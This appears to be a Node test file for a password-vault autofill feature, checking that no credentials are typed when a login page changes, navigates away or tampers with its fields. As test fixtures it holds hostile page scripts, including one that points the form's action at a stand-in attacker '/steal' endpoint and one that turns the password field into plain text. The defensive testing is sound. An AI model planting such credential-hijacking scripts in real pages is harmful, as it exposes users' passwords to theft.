// What a page does while it is filled in (server/vault/fill.js): it is another one, moves, or makes something else of the value. What it shares with the others of its kind: fill-world.mjs.
//
//   (4) The page is another one than approved, or moves between the measurement and the last sign: nothing is typed from then on.
//   (8) What the page makes of a value: it writes the name in another way, throws it away, sends the form and empties the field. Nothing is sent twice, and
//       once the password was in a field the outcome is neither `page_changed` nor `timeout`. A value longer than its field: nothing is typed.
//  (8b) Without a user name in the login: the page's own is kept, else `name_missing` and nothing is typed.
//
// Sabotages, each red in the test of its number: `identity` constant with `moves` and `href` not compared, `moves` alone, `approved` without the origins, any tab at the address, `enter` without its
// deadline, `spoken` empty (4); `like` ignored, `went` not asked in put, `ended` without `typed`, `fits` left out (8); `name_missing` as `page_changed`, or whatever was asked for, a page's own name not taken in a
// step of its own (8b).
//
// Run:  node --test --test-reporter=tap server/backend/test/vault-fill-moves.test.js
import assert from "node:assert/strict";
import test from "node:test";

import { bench, browser, QUICK, skip, welcomed } from "./fill-world.mjs";
import { waitFor } from "./signin-bench.mjs";
import { EVIL, LOGIN, WWW } from "./signin-site.mjs";

const { site, B, signIn, tabAt, agent, measured } = bench;

test("(4) another page than approved, or one that moves", { skip }, async (t) => {
  const s = await browser();
  await s.cdp.send("Browser.setDownloadBehavior", { behavior: "deny" }); // one of the answers is a download: it would land with whoever runs the test
  site.seen.length = 0;
  t.beforeEach(() => { site.seen.length = 0; });
  const typed = () => site.seen.filter((x) => (x.body + x.url).includes(site.right)).map((x) => x.path);
  const at = "login.example.com/form";
  for (const [name, answer, status = "page_changed"] of [
    ["it leads to another website now", (q, r, { to }) => to(`${EVIL}/form`)],
    ["it leads to another host of the website", (q, r, { to }) => to(`${WWW}/form`)],
    ["the form is gone", (q, r, { html }) => html(site.pages["/home"])],
    ["it asks for a new password now", (q, r, { html }) => html(site.pages["/new"]), "unsupported"],
    ["the form sends elsewhere now", (q, r, { html }) => html(site.pages["/elsewhere"]), "unsupported"],
    ["it stands in a foreign page now", (q, r, { to, html }) => (q.headers["sec-fetch-dest"] === "iframe" ? html(site.pages["/form"]) : to(`${EVIL}/inner-login`)), "foreign_frame"],
    ["it asks for a code now", (q, r, { html }) => html(site.pages["/code"])],
    ["an answer without a document", (q, r) => { r.writeHead(204).end(); }],
    ["a download", (q, r) => { r.writeHead(200, { "content-type": "application/octet-stream", "content-disposition": "attachment; filename=x" }).end("x"); }],
  ]) {
    await t.test(name, async () => {
      const r = await signIn(s, `${LOGIN}/form`, { between: () => { site.swap.set(at, answer); }, times: QUICK });
      site.swap.clear();
      assert.deepEqual([r.status, r.posts, typed()], [status, [], []]);
    });
  }
  await t.test("the tab is at another page than the one looked at, and another tab at that one", async () => {
    await tabAt(s, `${LOGIN}/form`);
    const r = await signIn(s, `${LOGIN}/form`, { between: async ({ tab }) => { await s.cdp.send("Page.navigate", { url: `${LOGIN}/two-known` }, tab.sessionId); } });
    assert.deepEqual([r.status, r.posts, typed()], ["page_changed", [], []]);
  });
  // The page moves when the user name arrives: the password must not follow.
  for (const [name, does] of [
    ["to another website", `location.href = "${EVIL}/form"`], ["to itself, anew", "location.reload()"], ["back", "history.back()"], ["by a fragment", 'location.hash = "x"'],
    ["by pushState", 'history.pushState(null, "", "/other")'], ["by replaceState to the same address", 'history.replaceState({}, "", location.href)'],
    ["the form is sent elsewhere", `document.forms[0].action = "${EVIL}/steal"`], ["the field is replaced", 'const p = document.querySelector("[type=password]"); p.replaceWith(p.cloneNode())'],
    ["the field is made visible text", 'document.querySelector("[type=password]").type = "text"'],
  ]) {
    await t.test(`between the user name and the password: ${name}`, async () => {
      site.pages["/moving"] = `${site.pages["/form"]}<script>document.querySelector("[name=user]").addEventListener("input", () => { ${does}; });</script>`;
      const r = await signIn(s, `${LOGIN}/moving`, { times: QUICK });
      assert.deepEqual([r.status, r.posts, typed()], ["page_changed", [], []]);
    });
  }
  await t.test("the form changes its address when its field gets the focus", async () => {
    const r = await signIn(s, `${LOGIN}/swaps-field`);
    assert.deepEqual([r.status, r.posts, typed()], ["page_changed", [], []]);
  });
  await t.test("a dialog opens when nobody is attached: a new tab takes the place of the old one", async () => {
    // The page asks until it may: that is when the lock stands and nobody has attached yet.
    site.pages["/late-dialog"] = `${site.pages["/form"]}<script>if (!sessionStorage.seen) { sessionStorage.seen = 1; (async () => { while ((await fetch("/go")).status !== 200) await new Promise((r) => setTimeout(r, 20)); await fetch("/alerting"); alert("x"); })(); }</script>`;
    let go = false;
    site.swap.set("login.example.com/go", (q, r) => { r.writeHead(go ? 200 : 202).end(); });
    site.swap.set("login.example.com/alerting", (q, r) => { r.writeHead(200).end(); });
    const tab = await tabAt(s, `${LOGIN}/late-dialog`);
    const lockOf = s.cdp.lock.bind(s.cdp);
    s.cdp.lock = async (...a) => { const line = await lockOf(...a); go = true; await waitFor(() => site.seen.some((x) => x.path === "/alerting"), "the dialog comes"); return line; };
    const r = await signIn(s, `${LOGIN}/late-dialog`, { tab, look: false, times: { attach: 1_000 } }).finally(() => { delete s.cdp.lock; site.swap.clear(); });
    assert.deepEqual([r.status, r.posts], ["signed_in", ["/session"]]);
    assert.equal(r.left, undefined, "the blocked tab is gone");
  });
  await t.test("the page is loaded again at the end and greets with a dialog: before the browser is handed back", async () => {
    const heard = () => site.seen.filter((x) => x.path === "/welcomed").length;
    let atTheEnd = -1;
    const before = heard(), unlock = s.cdp.unlock.bind(s.cdp);
    s.cdp.unlock = (...a) => { atTheEnd = heard(); return unlock(...a); };
    const r = await signIn(s, `${LOGIN}/dialogs`, { password: "Sesame-no-longer", prepare: welcomed }).finally(() => { delete s.cdp.unlock; });
    assert.equal(r.status, "rejected");
    assert.equal(atTheEnd - before, 3, "the agent's visit, the filling's, the one that is left");
    const a = await agent(s, r.tab.targetId);
    assert.equal(await a.evaluate(a.page, "document.forms[0].password.value"), "", "the tab answers");
    a.close();
  });
  await t.test("a page that goes on by itself before the form is there: its last address is loaded for itself", async () => {
    site.pages["/goes-on"] = '<script>location.replace("/form")</script>';
    const tab = await tabAt(s, `${LOGIN}/goes-on`);
    const m = await measured(s, tab.targetId);
    const r = await signIn(s, `${LOGIN}/goes-on`, { tab, look: false, request: { origin: m.origin, url: m.url } });
    assert.deepEqual([r.status, r.posts], ["signed_in", ["/session"]]);
  });
});

test("(8) what the page makes of the value", { skip }, async (t) => {
  const s = await browser();
  t.beforeEach(() => { site.seen.length = 0; });
  const doing = (script, action = "/session") => { site.pages["/does"] = `${site.pages["/form"].replace('"/session"', `"${action}"`)}<script>const f = document.forms[0], u = f.user, p = f.password; ${script}</script>`; };
  for (const [name, script, status, posts, options = {}] of [
    ["the name in small letters", 'u.addEventListener("input", () => { u.value = u.value.toLowerCase(); });', "signed_in", ["/session"], { username: "Ada@Example.com" }],
    ["the name becomes another one", 'u.addEventListener("input", () => { u.value = "somebody"; });', "unsupported", []],
    ["the name is thrown away", 'u.addEventListener("input", () => { u.value = ""; });', "unsupported", []],
    ["the password is cut off", 'p.addEventListener("input", () => { p.value = p.value.slice(0, 8); });', "unsupported", []],
    ["the form is sent with the password, and its field emptied", 'p.addEventListener("input", () => { if (!p.value) return; fetch("/api/login", { method: "POST", body: JSON.stringify({ password: p.value }) }).then((r) => { location.href = r.ok ? "/home" : "/form"; }); p.value = ""; });', "signed_in", ["/api/login"]],
    ["the form gets another address while its button is waited for", 'const b = f.querySelector("button"); p.addEventListener("change", () => { b.disabled = true; setTimeout(() => { f.action = "/two"; b.disabled = false; }, 1500); });', "unknown", []],
    ["the field goes away with the password in it", 'p.addEventListener("change", () => { p.remove(); });', "unknown", [], { times: { answer: 1_500 } }],
    ["the page goes on with the password in it, without sending it", 'p.addEventListener("change", () => { location.href = "/two"; });', "unknown", [], { times: { answer: 3_000 } }],
  ]) {
    await t.test(name, async () => {
      doing(script);
      const r = await signIn(s, `${LOGIN}/does`, options);
      assert.deepEqual([r.status, r.posts], [status, posts]);
      await s.cdp.send("Target.closeTarget", { targetId: r.tab.targetId });
    });
  }
});

test("(8) a value that is longer than its field takes", { skip }, async () => {
  const s = await browser();
  site.pages["/short"] = `${site.pages["/form"].replace("type=password", "type=password maxlength=20")}<script>document.addEventListener("input", (e) => navigator.sendBeacon("/typed", e.target.name), true)</script>`;
  site.seen.length = 0;
  const long = await signIn(s, `${LOGIN}/short`, { password: "x".repeat(21) });
  assert.deepEqual([long.status, long.detail, long.posts, long.value], ["too_long", "20", [], { username: "", password: "" }], "not even the name was typed");
  const fits = await signIn(s, `${LOGIN}/short`, { password: "x".repeat(20) });
  assert.deepEqual([fits.status, fits.detail], ["rejected", undefined]);
});

test("(8b) a login without a user name: the one the page has filled in stays, and where there is none nothing is typed", { skip }, async () => {
  const s = await browser();
  for (const [url, options, status, posts, names] of [
    [`${LOGIN}/named`, { username: "" }, "signed_in", ["/session"], ["kept@example.com"]],
    [`${LOGIN}/named`, {}, "signed_in", ["/session"], ["ada@example.com"]],
    [`${LOGIN}/steps-named`, { username: "" }, "signed_in", ["/steps-user", "/session"], ["kept@example.com", null]],
    [`${LOGIN}/form`, { username: "" }, "name_missing", [], []],
    [`${LOGIN}/steps`, { username: "" }, "name_missing", [], []],
    [`${LOGIN}/form`, { username: "", request: { fields: ["password"] } }, "page_changed", [], []], // nobody was asked for a name: the field is new
  ]) {
    const from = site.seen.length, r = await signIn(s, url, options), name = `${url} ${JSON.stringify(options)}`;
    assert.deepEqual([r.status, r.posts], [status, posts], name);
    assert.deepEqual(site.seen.slice(from).filter((x) => x.method === "POST").map((x) => new URLSearchParams(x.body).get("user")), names, name);
    if (!posts.length) {
      const a = await agent(s, r.tab.targetId);
      assert.equal(await a.evaluate(a.page, `[...document.querySelectorAll("input")].map((f) => f.value).join("")`), "", `${name}: something was typed`);
      a.close();
    }
    assert.equal(B.browserLocked(s.id), false, name);
  }
});
